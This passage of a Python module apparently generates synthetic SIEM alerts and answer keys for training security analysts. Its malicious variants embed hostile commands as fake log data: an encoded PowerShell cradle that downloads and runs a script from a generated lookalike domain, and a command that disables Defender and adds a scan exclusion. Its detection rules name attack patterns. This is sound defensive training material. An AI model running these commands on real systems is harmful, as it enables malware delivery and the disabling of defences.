"""Alert scenarios: each builds the log events behind one alert, plus the truth about it.

Every scenario has malicious and benign variants, and each variant leaves real evidence the analyst can find in
the SIEM (a success line, a change-calendar entry, a parent process, an intel hit...).

build(name, rng, t, variant=None, subtle=0) -> dict:
  rule, title, severity (rule's default), host, user, src, dest, events, entities,
  truth: {"disposition": tp_escalate | tp_tier1 | btp | fp, "severity": low|medium|high|critical, "why", "clue"},
  facts: values the story uses for questions, calendar: change-calendar entries, intel: indicators added,
  playbook: matching playbook id, mitre: technique ids
"""
import base64
import random
import string

from . import world as W
from .world import (USERS, hip, ev_linux, ev_win, ev_edr, ev_dns, ev_proxy, ev_fw, ev_web, ev_signin, ev_vpn, ev_mail,
                    internet_ip, benign_ip)

DISP = {"tp_escalate": "True positive - escalate to Incident Response",
        "tp_tier1": "True positive - handled at Tier 1 (blocked / failed, no compromise)",
        "btp": "Benign true positive - real activity, but expected / authorised",
        "fp": "False positive - the rule matched something harmless (needs tuning)"}
SEVS = ["low", "medium", "high", "critical"]

RULES = {}          # rule name -> description + logic (shown on the Detections page)


def rule(name, desc, logic, severity, mitre):
    RULES[name] = {"name": name, "desc": desc, "logic": logic, "severity": severity, "mitre": mitre}


rule("SSH Brute Force", "Many failed SSH logins from one source against a Linux server.",
     "index=linux action=failure | stats count by src_ip, host | where count > 20", "medium", ["T1110.001"])
rule("Password Spray Against Cloud Accounts", "One source fails to sign in to many different accounts.",
     "index=signin result=failure | stats dc(src_user) as accounts by src_ip | where accounts >= 6", "medium", ["T1110.003"])
rule("Account Lockout", "An account was locked out after repeated failed logons (Event 4740).",
     "index=wineventlog EventCode=4740", "low", ["T1110"])
rule("Impossible Travel", "Two sign-ins for one account from places too far apart for the time between them.",
     "index=signin result=success | iplocation src_ip | streamstats ... | where speed_kmh > 900", "medium", ["T1078"])
rule("MFA Push Spam", "Many MFA prompts denied or timed out for one account in a short time.",
     "index=signin mfa=denied OR mfa=timeout | stats count by src_user | where count >= 5", "high", ["T1621"])
rule("New Privileged Group Member", "An account was added to Domain Admins or Administrators (4728/4732).",
     "index=wineventlog (EventCode=4728 OR EventCode=4732) group IN (\"Domain Admins\",\"Administrators\")", "high", ["T1098"])
rule("Encoded PowerShell", "PowerShell started with an encoded (Base64) command line.",
     "index=edr process=powershell.exe (cmd=\"*-enc*\" OR cmd=\"*-EncodedCommand*\")", "high", ["T1059.001", "T1027"])
rule("Malware Detected", "The EDR detected known malware.", "index=edr sourcetype=edr:detection", "high", ["T1204.002"])
rule("Suspicious Scheduled Task", "A scheduled task was created that runs from a user-writable folder.",
     "index=wineventlog EventCode=4698 (task_command=\"*\\\\AppData\\\\*\" OR task_command=\"*\\\\Temp\\\\*\")", "medium", ["T1053.005"])
rule("Defender Protection Disabled", "Microsoft Defender real-time protection was turned off (5001).",
     "index=wineventlog EventCode=5001", "high", ["T1562.001"])
rule("Security Log Cleared", "The Windows Security audit log was cleared (1102).", "index=wineventlog EventCode=1102", "high", ["T1070.001"])
rule("Possible C2 Beaconing", "A host contacts the same rare destination at a very regular interval.",
     "index=proxy | bin _time span=1m | stats count by src, dest_domain | where count >= 20 (rare domain)", "medium", ["T1071.001"])
rule("DNS Tunneling Suspected", "Many long, random-looking subdomains of one domain.",
     "index=dns query_len>45 | stats dc(query) as uniq by src, domain | where uniq > 30", "medium", ["T1071.004"])
rule("Large Outbound Transfer", "A host sent an unusually large amount of data to the internet.",
     "index=firewall action=allowed dest_ip!=10.* | stats sum(bytes_out) as out by src_ip, dest_ip | where out > 200000000", "medium", ["T1048", "T1567"])
rule("Port Scan Detected", "One source touched many ports or hosts in a few minutes.",
     "index=firewall | stats dc(dest_port) as ports by src_ip | where ports > 15", "low", ["T1046"])
rule("Web Attack - SQL Injection", "SQL injection patterns in requests to the customer portal.",
     "index=web (uri=\"*UNION*SELECT*\" OR uri=\"*%27%20OR%20*\" OR useragent=\"*sqlmap*\")", "medium", ["T1190"])
rule("Possible Web Shell", "A script file in an upload folder is receiving command parameters.",
     "index=web uri_path=\"/uploads/*\" (uri=\"*cmd=*\" OR uri=\"*exec=*\")", "critical", ["T1505.003"])
rule("Inbound RDP From Internet", "Remote Desktop (3389) traffic from the internet to an internal host.",
     "index=firewall dest_port=3389 src_ip!=10.* action=allowed", "high", ["T1133", "T1021.001"])
rule("Phishing Link Clicked", "A user visited a URL from an email the gateway later classified as phishing.",
     "index=email verdict=phish | join url [search index=proxy]", "high", ["T1566.002"])
rule("Suspicious Email Delivered", "An email that failed authentication checks reached a mailbox.",
     "index=email action=delivered (spf=fail OR dmarc=fail)", "low", ["T1566"])
rule("Kerberoasting", "Many Kerberos service tickets requested with weak RC4 encryption (0x17).",
     "index=wineventlog EventCode=4769 ticket_encryption=0x17 | stats dc(service_name) by user, src_ip | where count > 3", "high", ["T1558.003"])
rule("Mass Copy To Removable Media", "Many files copied to a USB drive.", "index=edr signature=\"Removable media*\"", "medium", ["T1052.001"])
rule("Remote Service Creation (PsExec-like)", "A service was installed remotely on several hosts (7045 PSEXESVC).",
     "index=wineventlog EventCode=7045 service_name=PSEXESVC | stats dc(host) by user", "high", ["T1021.002", "T1569.002"])


FORCE = {}          # story chains set {"user": ..., "ip": ...} so several scenarios hit the same victim / attacker


def _u(rng, pool):
    pool = list(pool)
    f = FORCE.get("user")
    return f if f in pool else rng.choice(pool)


def _ip(rng):
    return FORCE.get("ip") or internet_ip(rng)


def rnd(rng, a, b):
    return a + rng.random() * (b - a)


def _res(**kw):
    kw.setdefault("calendar", [])
    kw.setdefault("intel", [])
    kw.setdefault("facts", {})
    kw.setdefault("entities", [])
    kw.setdefault("dest", "")
    meta = RULES[kw["rule"]]
    kw.setdefault("severity", meta["severity"])
    kw.setdefault("mitre", meta["mitre"])
    kw["events"].sort(key=lambda e: e["_time"])
    return kw


def cal(t, who, what):
    return {"time": t, "who": who, "what": what}


def rand_label(rng, n):
    return "".join(rng.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def evil_domain(rng):
    return rng.choice(["cdn-sync", "update-check", "msft-telemetry", "cloud-sync", "office-cdn", "sys-metrics"]) + \
        "-" + rand_label(rng, 4) + rng.choice([".top", ".xyz", ".info", ".click"])


# ================================================================== scenarios
def ssh_brute(rng, t, variant, subtle):
    ip = rng.choice(["203.0.113.66"] + W.POOL_INTERNET[:60]) if variant == "fail" and not FORCE.get("ip") else _ip(rng)
    n = int(rnd(rng, 40, 120)) if subtle == 0 else int(rnd(rng, 25, 45))
    t0 = t - rnd(rng, 600, 1500)
    names = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "deploy", "jsmith", "git", "user"]
    ev = []
    for i in range(n):
        u = rng.choice(names)
        ev.append(ev_linux(t0 + i * rnd(rng, 2, 9), "WEB01", "failure", u, ip, invalid=u not in ("root", "deploy", "jsmith")))
    last = ev[-1]["_time"]
    facts = {"attacker_ip": ip, "failures": n, "success": False, "first": ev[0]["_time"], "last": last}
    if variant == "success":
        acct = rng.choice(["deploy", "jsmith"])
        ev.append(ev_linux(last + rnd(rng, 3, 20), "WEB01", "success", acct, ip))
        facts.update(success=True, success_user=acct)
        if subtle == 0:
            ev.append(ev_linux(last + 60, "WEB01", f"sudo: {acct} : TTY=pts/0 ; PWD=/home/{acct} ; USER=root ; COMMAND=/bin/bash", acct, ip, proc="sudo"))
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"After {n} failures, {ip} logged in successfully as '{acct}'. The attack worked - WEB01 is compromised.",
                 "clue": f"An 'Accepted password for {acct}' line from the SAME IP ({ip}) right after the failures."}
    else:
        truth = {"disposition": "tp_tier1", "severity": "medium",
                 "why": f"A real brute-force attack ({n} failures from {ip}), but no login from that IP succeeded. Block the IP and close.",
                 "clue": f"Only 'Failed password' lines from {ip} - no 'Accepted' line from it."}
    return _res(rule="SSH Brute Force", title=f"SSH brute force against WEB01 from {ip}", host="WEB01", user="", src=ip,
                events=ev, truth=truth, facts=facts, playbook="pb_brute", entities=[ip, "WEB01"])


def spray(rng, t, variant, subtle):
    ip = _ip(rng)
    victims = rng.sample(list(USERS), int(rnd(rng, 8, 14)))
    t0 = t - rnd(rng, 900, 1800)
    ev = []
    for i, u in enumerate(victims):
        for k in range(rng.randint(1, 2)):
            ev.append(ev_signin(t0 + i * rnd(rng, 20, 60) + k * 5, u, ip, "Amsterdam", "NL", result="failure", mfa="-",
                                isp="Cloud hosting (VPS)", reason="Invalid username or password"))
    facts = {"attacker_ip": ip, "accounts": len(victims), "success": False}
    if variant == "success":
        v = rng.choice(victims)
        ev.append(ev_signin(ev[-1]["_time"] + rnd(rng, 30, 120), v, ip, "Amsterdam", "NL", result="success", mfa="not required (legacy auth)",
                            isp="Cloud hosting (VPS)", app="Exchange Online (IMAP)"))
        facts.update(success=True, success_user=v)
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"Password spray from {ip}: {len(victims)} accounts tried and {v}'s sign-in SUCCEEDED through legacy IMAP (no MFA).",
                 "clue": f"A result=success line for {v} from the spraying IP."}
    else:
        truth = {"disposition": "tp_tier1", "severity": "medium",
                 "why": f"Password spray from {ip} against {len(victims)} accounts - every attempt failed. Block the IP, check no success, close.",
                 "clue": "Every sign-in from the IP is result=failure."}
    return _res(rule="Password Spray Against Cloud Accounts", title=f"Password spray from {ip} ({len(victims)} accounts)", host="EntraID",
                user="", src=ip, events=ev, truth=truth, facts=facts, playbook="pb_brute", entities=[ip])


def lockout(rng, t, variant, subtle):
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    t0 = t - rnd(rng, 300, 900)
    ev = [ev_win(t0 + i * rnd(rng, 4, 15), 4625, "DC01", u, src_ip=hip(host), logon_type=2, status="0xC000006A",
                 failure_reason="Unknown user name or bad password", workstation=host) for i in range(5)]
    ev.append(ev_win(ev[-1]["_time"] + 1, 4740, "DC01", u, workstation=host))
    cal_ = []
    if variant == "benign":
        ev.append(ev_win(ev[-1]["_time"] + rnd(rng, 300, 600), 4724, "DC01", "hrivera", target_user=u))
        ev.append(ev_win(ev[-1]["_time"] + 60, 4624, "DC01", u, src_ip=hip(host), logon_type=2, workstation=host))
        cal_.append(cal(ev[-2]["_time"], "Help Desk (hrivera)", f"Ticket HD-{rng.randint(4000, 4999)}: {USERS[u]['name']} locked out after password change - reset & unlocked"))
        truth = {"disposition": "btp", "severity": "low",
                 "why": f"{USERS[u]['name']} mistyped a new password 5 times at their OWN workstation ({host}); Help Desk reset it and they logged in.",
                 "clue": f"Failures come from the user's own workstation {host}, then a 4724 reset by hrivera (Help Desk ticket on the calendar)."}
    else:
        src = internet_ip(rng) if False else hip(rng.choice([USERS[x]["host"] for x in USERS if x != u]))
        for e in ev[:5]:
            e["src_ip"] = src
            e["_raw"] = e["_raw"].replace(hip(host), src)
        truth = {"disposition": "tp_escalate", "severity": "medium",
                 "why": f"{u} was locked out by failures coming from ANOTHER machine ({W.IP2HOST.get(src, src)}), not their own. Someone is guessing their password from inside the network.",
                 "clue": f"The 4625 events' src_ip is {src}, which is not {u}'s workstation ({hip(host)})."}
    return _res(rule="Account Lockout", title=f"Account locked out: {u}", host="DC01", user=u, src=ev[0]["src_ip"], events=ev,
                truth=truth, calendar=cal_, facts={"user": u, "src_ip": ev[0]["src_ip"]}, playbook="pb_brute", entities=[u])


def travel(rng, t, variant, subtle):
    u = rng.choice(["fliu", "lbrooks"] if variant == "benign" else [x for x in USERS if not USERS[x].get("traveler")])
    t1 = t - rnd(rng, 3000, 5000)
    ev = [ev_signin(t1, u, W.OFFICE_IP, "Houston", "US", isp="Kestrel HQ (AT&T Fiber)", mfa="not required (trusted network)")]
    t2 = t1 + rnd(rng, 1200, 2400)
    cal_ = []
    if variant == "benign":
        vip = benign_ip(rng)
        city = rng.choice(["Chicago", "Atlanta", "Denver"])
        ev.append(ev_vpn(t2 - 120, u, vip, city, "172.16.8.44"))
        ev.append(ev_signin(t2, u, vip, city, "US", isp="Hotel WiFi (Marriott)", mfa="passed"))
        cal_.append(cal(t1 - 86400, "Sales (lbrooks)", f"{USERS[u]['name']} travelling to {city} for a customer visit this week"))
        truth = {"disposition": "btp", "severity": "low",
                 "why": f"{USERS[u]['name']} is a known traveller, the trip is on the calendar, the login passed MFA and came with a VPN connection from {city}.",
                 "clue": "Travel entry on the calendar, mfa=passed, and a matching VPN connect."}
        facts = {"user": u, "city": city, "malicious": False}
    else:
        bad = _ip(rng)
        W.intel_add(bad, "ip", "suspicious", "Hosting provider IP seen in account-takeover attempts")
        ev.append(ev_signin(t2, u, bad, "Lagos", "NG", isp="Cloud hosting (VPS)", mfa="passed (phone approved)"))
        ev.append(ev_signin(t2 + rnd(rng, 60, 300), u, bad, "Lagos", "NG", isp="Cloud hosting (VPS)", mfa="passed", app="Exchange Online - New-InboxRule"))
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"{u} signed in from Houston, then {int((t2 - t1) / 60)} minutes later from a hosting provider in Nigeria, and immediately created an inbox rule. Classic account takeover.",
                 "clue": "Hosting-provider ISP, no travel on the calendar, and a New-InboxRule right after the sign-in."}
        facts = {"user": u, "bad_ip": bad, "malicious": True}
    return _res(rule="Impossible Travel", title=f"Impossible travel for {u}", host="EntraID", user=u, src=ev[1]["src_ip"], events=ev,
                truth=truth, calendar=cal_, facts=facts, playbook="pb_travel", entities=[u, ev[-1]["src_ip"]])


def mfa_spam(rng, t, variant, subtle):
    u = _u(rng, USERS)
    t0 = t - rnd(rng, 600, 1200)
    if variant == "malicious":
        bad = _ip(rng)
        ev = [ev_signin(t0 + i * rnd(rng, 30, 70), u, bad, "Bucharest", "RO", result="failure", mfa=rng.choice(["denied", "timeout"]),
                        isp="Cloud hosting (VPS)", reason="MFA denied by user") for i in range(int(rnd(rng, 8, 15)))]
        ev.append(ev_signin(ev[-1]["_time"] + 40, u, bad, "Bucharest", "RO", result="success", mfa="passed (phone approved)", isp="Cloud hosting (VPS)"))
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"An attacker with {u}'s password spammed MFA pushes until the user approved one. The final sign-in succeeded from Romania.",
                 "clue": "Many denied/timeout pushes from a foreign hosting IP, then one 'passed'."}
        facts = {"user": u, "bad_ip": bad, "malicious": True}
    else:
        home = benign_ip(rng)
        ev = [ev_signin(t0 + i * rnd(rng, 30, 70), u, home, USERS[u]["city"], "US", result="failure", mfa="timeout", isp="Comcast Cable",
                        reason="MFA timed out") for i in range(5)]
        ev.append(ev_signin(ev[-1]["_time"] + 200, u, home, USERS[u]["city"], "US", result="success", mfa="passed", isp="Comcast Cable"))
        truth = {"disposition": "btp", "severity": "low",
                 "why": f"{u} was at home ({USERS[u]['city']}, their usual ISP) and their phone kept timing out; they then approved from the same IP. Same place every time.",
                 "clue": "Every attempt is from the same home IP in the user's own city, all 'timeout' (not 'denied')."}
        facts = {"user": u, "malicious": False}
    return _res(rule="MFA Push Spam", title=f"Repeated MFA prompts for {u}", host="EntraID", user=u, src=ev[0]["src_ip"], events=ev,
                truth=truth, facts=facts, playbook="pb_travel", entities=[u, ev[0]["src_ip"]])


def new_admin(rng, t, variant, subtle):
    acct = rng.choice(["svc_update", "admin2", "helpdesk_tmp", "sql_svc2", "backup_adm"])
    t0 = t - rnd(rng, 600, 1800)
    cal_ = []
    if variant == "benign":
        actor = "jsmith"
        ev = [ev_win(t0 - 60, 4624, "DC01", actor, logon_type=10, src_ip=hip("WS05"), workstation="WS05"),
              ev_win(t0, 4720, "DC01", actor, target_user=acct),
              ev_win(t0 + 30, 4728, "DC01", actor, target_user=acct, group="Domain Admins")]
        cal_.append(cal(t0 - 3600, "IT (jsmith)", f"CHG-{rng.randint(1000, 1999)}: create service account '{acct}' for the new monitoring tool (approved by IT manager)"))
        truth = {"disposition": "btp", "severity": "low",
                 "why": f"jsmith (Systems Administrator) created '{acct}' from their own workstation during the day, matching an approved change on the calendar.",
                 "clue": "Change-calendar entry naming the account, created by an IT admin from WS05."}
    else:
        actor = rng.choice(["hrivera", "cdiaz"])
        src_host = rng.choice(["WS03", "WS11", "WS12"])
        ev = [ev_win(t0 - 120, 4624, "DC01", actor, logon_type=10, src_ip=hip(src_host), workstation=src_host),
              ev_win(t0, 4720, "DC01", actor, target_user=acct),
              ev_win(t0 + 20, 4728, "DC01", actor, target_user=acct, group="Domain Admins"),
              ev_win(t0 + 300, 4624, "DC01", acct, logon_type=3, src_ip=hip(src_host), workstation=src_host)]
        truth = {"disposition": "tp_escalate", "severity": "critical",
                 "why": f"'{acct}' was created and put in Domain Admins by {actor} over RDP from {src_host} with no change ticket, then used minutes later. Someone has admin control of the domain.",
                 "clue": f"No change entry; the actor logged in over RDP (type 10) from {src_host}; the new account logged on right after."}
    return _res(rule="New Privileged Group Member", title=f"'{acct}' added to Domain Admins", host="DC01", user=actor, src=ev[0].get("src_ip", ""),
                events=ev, truth=truth, calendar=cal_, facts={"account": acct, "actor": actor}, playbook="pb_new_admin", entities=[acct, actor])


def _b64ps(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


def enc_ps(rng, t, variant, subtle):
    t0 = t - rnd(rng, 300, 1500)
    if variant == "benign":
        cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + _b64ps("Get-Service wuauserv | Restart-Service -Force")
        ev = [ev_edr(t0, "SCCM01", "svc_sccm", "powershell.exe", "CcmExec.exe", cmd)]
        calx = [cal(t0 - 7200, "IT (jsmith)", "Nightly maintenance: SCCM restarts the Windows Update service on servers (encoded command)")]
        truth = {"disposition": "btp", "severity": "low",
                 "why": "The decoded command just restarts the Windows Update service, launched by the SCCM agent (CcmExec.exe) as svc_sccm - documented IT maintenance.",
                 "clue": "Parent CcmExec.exe, signed, decodes to Restart-Service wuauserv, matching the calendar."}
        return _res(rule="Encoded PowerShell", title="Encoded PowerShell on SCCM01", host="SCCM01", user="svc_sccm", src="", events=ev,
                    truth=truth, calendar=calx, facts={"decoded": "Get-Service wuauserv | Restart-Service -Force", "parent": "CcmExec.exe"}, playbook="pb_powershell",
                    entities=["SCCM01"])
    u = _u(rng, [x for x in USERS if not USERS[x].get("admin")])
    host = USERS[u]["host"]
    dom = evil_domain(rng)
    payload = f"IEX (New-Object Net.WebClient).DownloadString('http://{dom}/a.ps1')"
    cmd = "powershell.exe -nop -w hidden -enc " + _b64ps(payload)
    ev = [ev_edr(t0 - 20, host, u, "WINWORD.EXE", "OUTLOOK.EXE", f"\"C:\\Program Files\\Microsoft Office\\WINWORD.EXE\" /n \"C:\\Users\\{u}\\Downloads\\Invoice_{rng.randint(1000, 9999)}.docm\""),
          ev_edr(t0, host, u, "powershell.exe", "WINWORD.EXE", cmd),
          ev_dns(t0 + 2, host, dom, answer=internet_ip(rng)),
          ev_proxy(t0 + 3, host, u, f"http://{dom}/a.ps1", 420, 18832, "Uncategorized", ua="Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1")]
    W.intel_add(dom, "domain", "unknown" if subtle else "malicious", "Newly registered domain" if subtle else "Payload host linked to a loader campaign")
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"Word (opened from an email attachment) launched hidden PowerShell that downloads and runs a script from {dom}. Malware ran on {host}.",
             "clue": "Parent WINWORD.EXE, '-w hidden', decodes to IEX ... DownloadString, followed by a request to the domain."}
    return _res(rule="Encoded PowerShell", title=f"Encoded PowerShell on {host}", host=host, user=u, src="", dest=dom, events=ev, truth=truth,
                facts={"decoded": payload, "parent": "WINWORD.EXE", "domain": dom, "user": u, "host": host}, playbook="pb_powershell",
                entities=[host, u, dom], intel=[dom])


def malware(rng, t, variant, subtle):
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    t0 = t - rnd(rng, 300, 1200)
    fname = rng.choice(["invoice_viewer.exe", "chrome_update.exe", "freight_rates.pdf.exe", "setup_zoom.exe"])
    sha = W._h(fname, t0)[:64]
    fam = rng.choice(["AgentTesla (info stealer)", "Remcos (remote access trojan)", "QakBot (loader)"])
    W.intel_add(sha, "sha256", "malicious", fam)
    if variant == "blocked":
        ev = [ev_proxy(t0 - 30, host, u, f"http://files-{rand_label(rng, 5)}.top/{fname}", 600, 812_000, "Uncategorized"),
              ev_edr(t0, host, u, fname, "explorer.exe", f"C:\\Users\\{u}\\Downloads\\{fname}", sha=sha, action="quarantined", signature=fam, signed=False)]
        truth = {"disposition": "tp_tier1", "severity": "medium",
                 "why": f"Real malware ({fam}) was downloaded but the EDR quarantined it before it ran. No child processes or network activity followed.",
                 "clue": "action=quarantined, and no process or connections from the file afterwards."}
    else:
        c2 = evil_domain(rng)
        W.intel_add(c2, "domain", "malicious", f"{fam.split(' ')[0]} command-and-control")
        ev = [ev_proxy(t0 - 30, host, u, f"http://files-{rand_label(rng, 5)}.top/{fname}", 600, 812_000, "Uncategorized"),
              ev_edr(t0, host, u, fname, "explorer.exe", f"C:\\Users\\{u}\\Downloads\\{fname}", sha=sha, action="detected", signature=fam, signed=False),
              ev_edr(t0 + 5, host, u, fname, "explorer.exe", f"C:\\Users\\{u}\\Downloads\\{fname}", sha=sha, signed=False)]
        for i in range(8):
            ev.append(ev_proxy(t0 + 20 + i * 61, host, u, f"https://{c2}/gate.php", 950, 230, "Uncategorized"))
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"The EDR only DETECTED (did not block) {fam}; the file started and then connected to {c2} every minute. The host is infected.",
                 "clue": "action=detected (not quarantined), a process_start for the file, then regular requests to an unknown domain."}
    return _res(rule="Malware Detected", title=f"{fam.split(' ')[0]} detected on {host}", host=host, user=u, src="", events=ev, truth=truth,
                facts={"sha256": sha, "file": fname, "family": fam, "host": host, "ran": variant != "blocked"}, playbook="pb_malware",
                entities=[host, u, sha], intel=[sha])


def sched_task(rng, t, variant, subtle):
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    t0 = t - rnd(rng, 300, 1500)
    if variant == "benign":
        name = "\\Adobe Acrobat Update Task"
        cmd = f"C:\\Users\\{u}\\AppData\\Local\\Adobe\\ARM\\1.0\\AdobeARM.exe"
        ev = [ev_win(t0, 4698, host, u, task_name=name, task_command=cmd),
              ev_edr(t0 - 5, host, "SYSTEM", "msiexec.exe", "CcmExec.exe", "msiexec.exe /i AcroRdrUpdate.msi /qn")]
        calx = [cal(t0 - 3600, "IT (SCCM)", "Software deploy: Adobe Acrobat Reader update to all workstations")]
        truth = {"disposition": "btp", "severity": "low",
                 "why": "Adobe's own updater task, created during the SCCM-pushed Acrobat update on the calendar. Signed vendor binary.",
                 "clue": "Task named for Adobe, created seconds after the SCCM msiexec install, matches the calendar."}
        return _res(rule="Suspicious Scheduled Task", title=f"Scheduled task created on {host}", host=host, user=u, src="", events=ev,
                    truth=truth, calendar=calx, facts={"task": name}, playbook="pb_malware", entities=[host])
    name = "\\" + rng.choice(["OneDriveSyncHelper", "GoogleUpdateTaskMachineUAx", "WindowsTelemetryCheck"])
    cmd = f"C:\\Users\\{u}\\AppData\\Roaming\\{rand_label(rng, 6)}\\svch0st.exe"
    ev = [ev_edr(t0 - 40, host, u, "svch0st.exe", "powershell.exe", cmd, signed=False),
          ev_win(t0, 4698, host, u, task_name=name, task_command=cmd, trigger="At logon")]
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"A task disguised as {name.strip(chr(92))} runs 'svch0st.exe' (zero, not o) from the user's AppData at every logon - malware persistence.",
             "clue": "Misspelled svch0st.exe, unsigned, launched from AppData by PowerShell; no software deploy on the calendar."}
    return _res(rule="Suspicious Scheduled Task", title=f"Scheduled task created on {host}", host=host, user=u, src="", events=ev, truth=truth,
                facts={"task": name, "binary": cmd}, playbook="pb_malware", entities=[host, u])


def defender_off(rng, t, variant, subtle):
    t0 = t - rnd(rng, 300, 1500)
    if variant == "benign":
        host = rng.choice(["APP01", "FS01"])
        ev = [ev_win(t0 - 120, 4624, host, "jsmith", logon_type=10, src_ip=hip("WS05"), workstation="WS05"),
              ev_win(t0, 5001, host, "jsmith", process="MpCmdRun.exe")]
        calx = [cal(t0 - 1800, "IT (jsmith)", f"CHG-{rng.randint(2000, 2999)}: {host} - temporarily disable Defender real-time scan to troubleshoot app performance (30 min)")]
        truth = {"disposition": "btp", "severity": "low",
                 "why": f"jsmith disabled real-time protection on {host} under an approved, time-boxed change. Follow up that it was turned back on.",
                 "clue": "Matching change entry, admin RDP from WS05 right before."}
        return _res(rule="Defender Protection Disabled", title=f"Defender real-time protection off on {host}", host=host, user="jsmith", src="",
                    events=ev, truth=truth, calendar=calx, facts={"host": host}, playbook="pb_malware", entities=[host])
    u = _u(rng, [x for x in USERS if not USERS[x].get("admin")])     # the story is "a normal user turned it off" - never an admin
    host = USERS[u]["host"]
    cmd = "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\\ProgramData\\svc"
    ev = [ev_edr(t0 - 3, host, u, "powershell.exe", "cmd.exe", cmd), ev_win(t0, 5001, host, u, process="powershell.exe")]
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"Defender was switched off AND a folder excluded from scanning on {host}, by a normal user's session via cmd/PowerShell - attackers do this right before dropping tools.",
             "clue": "Set-MpPreference -DisableRealtimeMonitoring plus an exclusion path; no change ticket; non-admin user."}
    return _res(rule="Defender Protection Disabled", title=f"Defender real-time protection off on {host}", host=host, user=u, src="", events=ev,
                truth=truth, facts={"host": host, "exclusion": "C:\\ProgramData\\svc"}, playbook="pb_malware", entities=[host, u])


def log_cleared(rng, t, variant, subtle):
    host = rng.choice(["FS01", "APP01", "DC02"])
    t0 = t - rnd(rng, 300, 1500)
    if variant == "benign":
        ev = [ev_win(t0, 1102, host, "rcole")]
        calx = [cal(t0 - 7200, "IT (rcole)", f"CHG-{rng.randint(3000, 3999)}: {host} rebuilt from image today - logs cleared after baseline config, before going live")]
        truth = {"disposition": "btp", "severity": "low",
                 "why": f"{host} was rebuilt today under an approved change and rcole cleared the build logs before go-live.",
                 "clue": "Change-calendar entry for the rebuild by the same admin."}
        return _res(rule="Security Log Cleared", title=f"Security log cleared on {host}", host=host, user="rcole", src="", events=ev,
                    truth=truth, calendar=calx, facts={"host": host}, playbook="pb_malware", entities=[host])
    actor = rng.choice(["svc_backup", "hrivera"])
    ev = [ev_win(t0 - 400, 4624, host, actor, logon_type=3, src_ip=hip("WS12"), workstation="WS12"),
          ev_win(t0 - 200, 7045, host, actor, service_name=rand_label(rng, 8), image_path="C:\\Windows\\Temp\\" + rand_label(rng, 6) + ".exe"),
          ev_win(t0, 1102, host, actor)]
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"{actor} logged on from WS12, installed a randomly named service from C:\\Windows\\Temp, then cleared the Security log - covering tracks.",
             "clue": "Service install (7045) from Temp just before the 1102; no change entry."}
    return _res(rule="Security Log Cleared", title=f"Security log cleared on {host}", host=host, user=actor, src="", events=ev, truth=truth,
                facts={"host": host, "actor": actor}, playbook="pb_malware", entities=[host, actor])


def beacon(rng, t, variant, subtle):
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    t0 = t - rnd(rng, 2400, 3600)
    if variant == "benign":
        dom = "telemetry.dispatchpro.example"
        W.intel_add(dom, "domain", "clean", "DispatchPro routing software licence check (vendor)")
        period, jitter, cat = 300, 3, "Business"
        calx = [cal(t0 - 86400 * 3, "Dispatch IT", "DispatchPro 9.2 rolled out to dispatch workstations (licence check every 5 min)")]
        why = f"DispatchPro, the company's routing software, checks its licence every 5 minutes. Known vendor domain, on the calendar."
        disp, sev, clue = "btp", "low", "Vendor domain in intel as clean, 5-minute interval, rollout on the calendar."
    else:
        dom = evil_domain(rng)
        W.intel_add(dom, "domain", "unknown" if subtle else "malicious", "Registered 3 days ago" if subtle else "Known C2 infrastructure")
        period, jitter, cat = rng.choice([60, 60, 120]), rng.choice([1, 2, 4]), "Uncategorized"
        calx = []
        why = f"{host} contacts {dom} every {period}s like clockwork, day and night, with tiny requests - malware checking in with its controller."
        disp, sev, clue = "tp_escalate", "high", f"Uncategorized new domain, {period}s interval with ~{jitter}s jitter, small fixed request sizes."
    ev = []
    k = 0
    tt = t0
    while tt < t:
        ev.append(ev_proxy(tt, host, u, f"https://{dom}/{'api/ping' if variant != 'benign' else 'licence/check'}", 410 + rng.randint(0, 20), 160 + rng.randint(0, 40), cat))
        tt += period + rng.uniform(-jitter, jitter)
        k += 1
    return _res(rule="Possible C2 Beaconing", title=f"Regular connections from {host} to {dom}", host=host, user=u, src=hip(host), dest=dom,
                events=ev, truth={"disposition": disp, "severity": sev, "why": why, "clue": clue}, calendar=calx,
                facts={"domain": dom, "interval": period, "count": k, "host": host}, playbook="pb_beacon", entities=[host, dom], intel=[dom])


def dns_tunnel(rng, t, variant, subtle):
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    t0 = t - rnd(rng, 900, 1800)
    ev = []
    if variant == "benign":
        base = "avqs.mcafee-cloud.example"
        W.intel_add(base, "domain", "clean", "Antivirus cloud file-reputation lookups (vendor service)")
        for i in range(60):
            ev.append(ev_dns(t0 + i * 15, host, f"{rand_label(rng, 32)}.{rand_label(rng, 8)}.{base}", qtype="A"))
        truth = {"disposition": "fp", "severity": "low",
                 "why": "Long random-looking names, but under a known antivirus vendor's reputation-lookup domain - that's how its cloud lookups work. Tune the rule to exclude it.",
                 "clue": "Intel says the base domain is a clean AV service; normal A queries, normal answers."}
        fd = base
    else:
        fd = rand_label(rng, 6) + rng.choice([".top", ".xyz"])
        W.intel_add(fd, "domain", "unknown", "Domain registered 2 days ago")
        for i in range(int(rnd(rng, 120, 200))):
            ev.append(ev_dns(t0 + i * rnd(rng, 3, 8), host, f"{base64.b32encode(rng.randbytes(25)).decode().lower().rstrip('=')}.{fd}", qtype="TXT"))
        truth = {"disposition": "tp_escalate", "severity": "high",
